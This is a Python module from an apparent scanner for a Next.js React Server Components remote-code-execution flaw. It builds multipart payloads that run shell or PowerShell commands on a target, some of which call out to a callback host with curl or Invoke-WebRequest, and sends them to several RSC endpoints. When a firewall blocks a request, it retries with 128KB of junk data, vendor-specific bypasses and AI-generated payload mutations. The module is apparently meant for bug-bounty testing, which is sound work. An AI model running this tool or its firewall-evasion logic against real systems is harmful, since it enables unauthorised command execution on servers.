"""
RCE payload generation and testing for React2Shell vulnerability
"""

import os
import re
import secrets
import string
import random
import threading
import requests
import urllib3
from typing import Optional, Dict, Any, List, Union, Tuple
from urllib.parse import urlparse, urljoin

from .waf_bypasses import WAFBypassGenerator

# Suppress SSL warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


class PayloadTester:
    """
    Active RCE payload testing with OS fingerprinting and multiple payload variants.
    
    Integrates techniques from:
    - Assetnote react2shell-scanner (41*271=11111 math payload)
    - lachlan2k POC variants (Webpack gadget chains)
    - WAF bypass with junk data prepending
    - Callback verification for definitive RCE proof
    """
    
    # Deterministic math for RCE verification
    MATH_A = 41
    MATH_B = 271
    EXPECTED_RESULT = 11111  # 41 * 271
    
    # WAF bypass junk data size (bytes)
    DEFAULT_WAF_JUNK_SIZE = 128 * 1024  # 128KB
    
    def __init__(
        self,
        callback_url: Optional[str] = None,
        waf_junk_size: Optional[int] = None,
        timeout: int = 30,
        researcher: Optional[str] = None,
        ai_advisor: Optional[Any] = None,
        mode_config: Optional[Dict[str, Any]] = None
    ):
        """
        Initialize payload tester.

        Args:
            callback_url: Webhook URL for RCE verification (or CALLBACK_URL env var)
            waf_junk_size: Size of junk data for WAF bypass (default: 128KB)
            timeout: Request timeout in seconds (default: 30 for RCE tests)
            researcher: Bug bounty handle for X-Bug-Bounty-Handle header
            ai_advisor: AIAdvisor instance for AI RCE mutation (optional)
            mode_config: Scan mode configuration dict (optional)
        """
        # Check environment variable first, then argument
        self.callback_url = callback_url or os.environ.get('CALLBACK_URL')
        self.waf_junk_size = waf_junk_size or self.DEFAULT_WAF_JUNK_SIZE
        self.timeout = timeout
        self.researcher = researcher
        self._lock = threading.Lock()

        # WAF bypass generator for vendor-specific bypasses
        self.waf_bypass_generator = WAFBypassGenerator()

        # AI advisor for RCE payload mutation
        self.ai_advisor = ai_advisor
        self.mode_config = mode_config or {}

        # Stats
        self.rce_confirmed_count = 0
        self.ai_rce_attempts = 0
        self.ai_rce_successes = 0
        self.os_fingerprints: Dict[str, Dict[str, Any]] = {}  # host -> OS info
        self.successful_payloads: Dict[str, Dict[str, Any]] = {}  # host -> payload info
        self.waf_bypass_successes: Dict[str, str] = {}  # host -> bypass technique
    
    def generate_junk_data(self, size: Optional[int] = None) -> str:
        """
        Generate random junk data for WAF bypass
        
        Args:
            size: Size in bytes (default: self.waf_junk_size)
            
        Returns:
            Random string of specified size
        """
        size = size or self.waf_junk_size
        chars = string.ascii_letters + string.digits
        return ''.join(random.choice(chars) for _ in range(size))
    
    def build_rce_payload_unix(self, callback_url: Optional[str] = None) -> Dict[str, Any]:
        """
        Build Unix shell RCE payload using the Assetnote math calculation technique.
        Payload executes: echo $((41*271)) which outputs 11111
        """
        callback = callback_url or self.callback_url
        
        # Build the shell command
        if callback:
            cmd = f'sh -c "result=$((41*271)); curl -s {callback}?r=$result"'
        else:
            cmd = 'sh -c "echo $((41*271))"'
        
        return self._build_multipart_payload(cmd)
    
    def build_rce_payload_windows(self, callback_url: Optional[str] = None) -> Dict[str, Any]:
        """
        Build Windows PowerShell RCE payload.
        Payload executes: [int](41*271) which outputs 11111
        """
        callback = callback_url or self.callback_url
        
        # Build the PowerShell command
        if callback:
            cmd = f'powershell -c "$r=41*271; Invoke-WebRequest -Uri \'{callback}?r=$r\' -UseBasicParsing"'
        else:
            cmd = 'powershell -c "41*271"'
        
        return self._build_multipart_payload(cmd)
    
    def _build_multipart_payload(self, command: str) -> Dict[str, Any]:
        """
        Build multipart form data payload for RCE.
        Based on Assetnote scanner technique.
        """
        import io
        
        boundary = '----WebKitFormBoundary' + secrets.token_hex(8)
        
        # Build multipart body
        body_parts = []
        
        # Action ID field
        body_parts.append(f'--{boundary}\r\n')
        body_parts.append('Content-Disposition: form-data; name="0"\r\n')
        body_parts.append('\r\n')
        body_parts.append('x\r\n')
        
        # Command field
        body_parts.append(f'--{boundary}\r\n')
        body_parts.append('Content-Disposition: form-data; name="1"\r\n')
        body_parts.append('\r\n')
        body_parts.append(f'{command}\r\n')
        
        body_parts.append(f'--{boundary}--\r\n')
        
        body = ''.join(body_parts)
        
        headers = {
            'Content-Type': f'multipart/form-data; boundary={boundary}',
            'Next-Action': 'x',
            'Accept': '*/*',
        }
        
        if self.researcher:
            headers['X-Bug-Bounty-Handle'] = self.researcher
        
        return {
            'headers': headers,
            'body': body,
            'boundary': boundary
        }
    
    def _build_flight_payload(self, payload_obj: Dict[str, Any]) -> Dict[str, Any]:
        """
        Build React Flight protocol payload.
        Used for lachlan2k POC variants.
        """
        import json
        
        # Serialize to Flight protocol format
        flight_data = json.dumps(payload_obj)
        
        headers = {
            'Content-Type': 'text/x-component',
            'Next-Action': 'x',
            'Accept': '*/*',
        }
        
        if self.researcher:
            headers['X-Bug-Bounty-Handle'] = self.researcher
        
        return {
            'headers': headers,
            'body': flight_data
        }

    # RSC endpoints to test for RCE
    RSC_TEST_ENDPOINTS = [
        '/_next/rsc',
        '/api/__nextjs_action',
        '/_rsc',
        '/rsc',
        '/actions',
    ]

    def build_payload_from_ai_suggestion(
        self,
        suggestion: Dict[str, Any],
        callback_url: Optional[str] = None
    ) -> Dict[str, Any]:
        """
        Build a multipart payload from an AI-generated suggestion.

        Args:
            suggestion: AI suggestion dict with shell_command, encoding, etc.
            callback_url: Callback URL for RCE verification

        Returns:
            Payload dict with headers and body
        """
        shell_cmd = suggestion.get('shell_command', '')
        callback = callback_url or self.callback_url

        # If callback URL is available and not in command, append it
        if callback and 'curl' not in shell_cmd.lower() and 'wget' not in shell_cmd.lower():
            # Append callback verification
            shell_cmd = f'{shell_cmd}; curl -s "{callback}?ai=1"'

        # Build the multipart payload with the AI-suggested command
        return self._build_multipart_payload(shell_cmd)

    def test_rce(
        self,
        url: str,
        proxies: Optional[Dict[str, str]] = None,
        verify_ssl: Union[bool, str] = False,
        os_type: str = 'linux',
        enable_waf_bypass: bool = True,
        waf_type: Optional[str] = None,
        log_func: Optional[callable] = None
    ) -> Dict[str, Any]:
        """
        Test for RCE vulnerability by sending payloads and checking responses.

        Args:
            url: Target URL to test
            proxies: Optional proxy configuration
            verify_ssl: SSL verification (bool or path to CA cert)
            os_type: Target OS type ('linux' or 'windows')
            enable_waf_bypass: Whether to attempt WAF bypass with junk data
            waf_type: Detected WAF type for vendor-specific bypasses
            log_func: Optional logging function for status messages

        Returns:
            Dictionary with RCE test results
        """
        result = {
            'rce_confirmed': False,
            'payload_used': None,
            'successful_endpoint': None,
            'os_detected': os_type,
            'response_contains_result': False,
            'callback_triggered': False,
            'waf_bypass_technique': None,
            'error': None,
            'attempts': []
        }

        parsed = urlparse(url)
        host = parsed.netloc
        base_url = f"{parsed.scheme}://{parsed.netloc}"

        # Build payloads based on OS type
        if os_type == 'windows':
            payloads = [
                ('windows_powershell', self.build_rce_payload_windows()),
            ]
        else:
            payloads = [
                ('unix_shell', self.build_rce_payload_unix()),
            ]

        # Test each endpoint with each payload
        for endpoint in self.RSC_TEST_ENDPOINTS:
            test_url = urljoin(base_url, endpoint)

            for payload_name, payload_data in payloads:
                attempt = {
                    'endpoint': endpoint,
                    'payload': payload_name,
                    'status_code': None,
                    'success': False,
                    'waf_bypass_used': False
                }

                try:
                    # First attempt without WAF bypass
                    response, error_msg = self._send_payload(
                        test_url,
                        payload_data,
                        proxies=proxies,
                        verify_ssl=verify_ssl
                    )

                    attempt['status_code'] = response.status_code if response else None
                    if error_msg:
                        attempt['error'] = error_msg
                        if log_func:
                            log_func(f"[RCE] {endpoint}: {error_msg}", "DEBUG")

                    if response and self._check_rce_success(response):
                        result['rce_confirmed'] = True
                        result['payload_used'] = payload_name
                        result['successful_endpoint'] = endpoint
                        result['response_contains_result'] = True
                        attempt['success'] = True
                        result['attempts'].append(attempt)

                        # Track success
                        with self._lock:
                            self.rce_confirmed_count += 1
                            self.successful_payloads[host] = {
                                'payload': payload_name,
                                'endpoint': endpoint
                            }

                        return result

                    # Try WAF bypass if enabled and initial attempt got blocked
                    if enable_waf_bypass and response and response.status_code in [403, 406, 429]:
                        # First try generic junk data bypass
                        if log_func:
                            log_func(f"[WAF] Blocked ({response.status_code}), trying junk data bypass", "INFO")

                        attempt_waf = attempt.copy()
                        attempt_waf['waf_bypass_used'] = True
                        attempt_waf['bypass_technique'] = 'junk_data'

                        # Add junk data to payload
                        waf_payload = self._add_waf_bypass(payload_data)

                        response, error_msg = self._send_payload(
                            test_url,
                            waf_payload,
                            proxies=proxies,
                            verify_ssl=verify_ssl
                        )

                        attempt_waf['status_code'] = response.status_code if response else None
                        if error_msg:
                            attempt_waf['error'] = error_msg
                            if log_func:
                                log_func(f"[RCE] {endpoint} (WAF bypass): {error_msg}", "DEBUG")

                        if response and self._check_rce_success(response):
                            result['rce_confirmed'] = True
                            result['payload_used'] = f"{payload_name}_waf_bypass"
                            result['successful_endpoint'] = endpoint
                            result['response_contains_result'] = True
                            result['waf_bypass_technique'] = 'junk_data'
                            attempt_waf['success'] = True
                            result['attempts'].append(attempt_waf)

                            with self._lock:
                                self.rce_confirmed_count += 1
                                self.successful_payloads[host] = {
                                    'payload': payload_name,
                                    'endpoint': endpoint,
                                    'waf_bypass': True,
                                    'bypass_technique': 'junk_data'
                                }

                            return result

                        result['attempts'].append(attempt_waf)

                        # Try vendor-specific bypasses if WAF type is known
                        if waf_type and response.status_code in [403, 406, 429]:
                            if log_func:
                                log_func(f"[WAF] Trying {waf_type}-specific bypasses", "INFO")

                            vendor_bypasses = self.waf_bypass_generator.get_bypasses_for_waf(
                                waf_type, payload_data
                            )

                            for technique_name, bypass_payload in vendor_bypasses[:5]:  # Limit to 5 attempts
                                attempt_vendor = attempt.copy()
                                attempt_vendor['waf_bypass_used'] = True
                                attempt_vendor['bypass_technique'] = technique_name

                                response, error_msg = self._send_payload(
                                    test_url,
                                    bypass_payload,
                                    proxies=proxies,
                                    verify_ssl=verify_ssl
                                )

                                attempt_vendor['status_code'] = response.status_code if response else None
                                if error_msg:
                                    attempt_vendor['error'] = error_msg

                                if response and self._check_rce_success(response):
                                    result['rce_confirmed'] = True
                                    result['payload_used'] = f"{payload_name}_{technique_name}"
                                    result['successful_endpoint'] = endpoint
                                    result['response_contains_result'] = True
                                    result['waf_bypass_technique'] = technique_name
                                    attempt_vendor['success'] = True
                                    result['attempts'].append(attempt_vendor)

                                    # Record successful bypass
                                    self.waf_bypass_generator.record_success(waf_type, technique_name)

                                    with self._lock:
                                        self.rce_confirmed_count += 1
                                        self.successful_payloads[host] = {
                                            'payload': payload_name,
                                            'endpoint': endpoint,
                                            'waf_bypass': True,
                                            'bypass_technique': technique_name,
                                            'waf_type': waf_type
                                        }
                                        self.waf_bypass_successes[host] = technique_name

                                    if log_func:
                                        log_func(f"[WAF] Bypass successful: {technique_name}", "FOUND")

                                    return result

                                result['attempts'].append(attempt_vendor)

                                # Stop if we get a non-blocked response
                                if response and response.status_code not in [403, 406, 429]:
                                    break

                            # AI RCE Mutation fallback (after all static/vendor bypasses fail)
                            if (self.mode_config.get('ai_rce_mutation') and
                                self.ai_advisor and self.ai_advisor.is_available and
                                response and response.status_code in [403, 406, 429]):

                                if log_func:
                                    log_func(f"[AI] All static payloads blocked, trying AI mutation", "INFO")

                                # Collect failed payload names
                                failed_payloads = [payload_name, f"{payload_name}_waf_bypass"]
                                if waf_type:
                                    failed_payloads.extend([f"{payload_name}_{t}" for t, _ in vendor_bypasses[:5]])

                                # Get AI suggestion
                                ai_suggestion = self.ai_advisor.suggest_rce_payload(
                                    target_url=url,
                                    os_type=os_type,
                                    failed_payloads=failed_payloads,
                                    response_code=response.status_code,
                                    response_body=response.text[:1000] if response.text else "",
                                    response_headers=dict(response.headers),
                                    waf_type=waf_type,
                                    callback_url=self.callback_url
                                )

                                if ai_suggestion:
                                    self.ai_rce_attempts += 1
                                    ai_payload_name = ai_suggestion.get('payload_name', 'ai_generated')

                                    attempt_ai = attempt.copy()
                                    attempt_ai['waf_bypass_used'] = True
                                    attempt_ai['bypass_technique'] = f"ai_{ai_payload_name}"
                                    attempt_ai['ai_generated'] = True

                                    # Build payload from AI suggestion
                                    ai_payload = self.build_payload_from_ai_suggestion(ai_suggestion)

                                    # Apply any custom headers from suggestion
                                    if ai_suggestion.get('headers'):
                                        ai_payload['headers'].update(ai_suggestion['headers'])

                                    response, error_msg = self._send_payload(
                                        test_url,
                                        ai_payload,
                                        proxies=proxies,
                                        verify_ssl=verify_ssl
                                    )

                                    attempt_ai['status_code'] = response.status_code if response else None
                                    if error_msg:
                                        attempt_ai['error'] = error_msg

                                    if response and self._check_rce_success(response):
                                        result['rce_confirmed'] = True
                                        result['payload_used'] = f"ai_{ai_payload_name}"
                                        result['successful_endpoint'] = endpoint
                                        result['response_contains_result'] = True
                                        result['waf_bypass_technique'] = f"ai_{ai_payload_name}"
                                        result['ai_generated'] = True
                                        attempt_ai['success'] = True
                                        result['attempts'].append(attempt_ai)

                                        with self._lock:
                                            self.rce_confirmed_count += 1
                                            self.ai_rce_successes += 1
                                            self.successful_payloads[host] = {
                                                'payload': ai_payload_name,
                                                'endpoint': endpoint,
                                                'waf_bypass': True,
                                                'bypass_technique': f"ai_{ai_payload_name}",
                                                'ai_generated': True
                                            }

                                        if log_func:
                                            log_func(f"[AI] RCE successful with AI-generated payload: {ai_payload_name}", "FOUND")

                                        # Log success for AI advisor stats
                                        self.ai_advisor.log_success()

                                        return result

                                    result['attempts'].append(attempt_ai)
                    else:
                        result['attempts'].append(attempt)

                except requests.exceptions.RequestException as e:
                    attempt['error'] = f"{type(e).__name__}: {str(e)[:500]}"
                    result['attempts'].append(attempt)
                except Exception as e:
                    attempt['error'] = f"{type(e).__name__}: {str(e)[:500]}"
                    result['attempts'].append(attempt)

        return result

    def _send_payload(
        self,
        url: str,
        payload_data: Dict[str, Any],
        proxies: Optional[Dict[str, str]] = None,
        verify_ssl: Union[bool, str] = False
    ) -> Tuple[Optional[requests.Response], Optional[str]]:
        """
        Send payload to target URL.

        Args:
            url: Target URL
            payload_data: Payload dictionary with 'headers' and 'body'
            proxies: Optional proxy configuration
            verify_ssl: SSL verification setting

        Returns:
            Tuple of (Response object or None on failure, error message or None)
        """
        try:
            response = requests.post(
                url,
                headers=payload_data['headers'],
                data=payload_data['body'],
                proxies=proxies,
                verify=verify_ssl,
                timeout=self.timeout,
                allow_redirects=False
            )
            return response, None
        except requests.exceptions.Timeout as e:
            return None, f"Timeout after {self.timeout}s"
        except requests.exceptions.ConnectionError as e:
            return None, f"Connection error: {str(e)[:100]}"
        except requests.exceptions.SSLError as e:
            return None, f"SSL error: {str(e)[:100]}"
        except requests.exceptions.RequestException as e:
            return None, f"Request error: {type(e).__name__}: {str(e)[:100]}"
        except Exception as e:
            return None, f"Unexpected error: {type(e).__name__}: {str(e)[:100]}"

    def _check_rce_success(self, response: requests.Response) -> bool:
        """
        Check if response indicates successful RCE.

        Looks for the expected math result (11111) in the response.

        Args:
            response: HTTP response object

        Returns:
            True if RCE appears successful
        """
        if not response or not response.text:
            return False

        # Check for expected result in response
        expected_str = str(self.EXPECTED_RESULT)

        # Look for the result in various formats
        patterns = [
            expected_str,  # Plain number
            f'"{expected_str}"',  # Quoted
            f"'{expected_str}'",  # Single quoted
            f'result={expected_str}',  # Assignment
            f'r={expected_str}',  # Short assignment
        ]

        response_text = response.text
        for pattern in patterns:
            if pattern in response_text:
                return True

        # Also check for regex pattern in case of surrounding content
        if re.search(rf'\b{expected_str}\b', response_text):
            return True

        return False

    def _add_waf_bypass(self, payload_data: Dict[str, Any]) -> Dict[str, Any]:
        """
        Add WAF bypass junk data to payload.

        Args:
            payload_data: Original payload dictionary

        Returns:
            Modified payload with junk data prepended
        """
        junk = self.generate_junk_data()

        # Create new payload with junk prepended to body
        new_payload = {
            'headers': payload_data['headers'].copy(),
            'body': junk + payload_data['body']
        }

        # Update boundary if present
        if 'boundary' in payload_data:
            new_payload['boundary'] = payload_data['boundary']

        return new_payload

    def get_stats(self) -> Dict[str, Any]:
        """
        Get payload tester statistics.

        Returns:
            Dictionary with statistics
        """
        with self._lock:
            return {
                'rce_confirmed_count': self.rce_confirmed_count,
                'os_fingerprints': dict(self.os_fingerprints),
                'successful_payloads': dict(self.successful_payloads)
            }

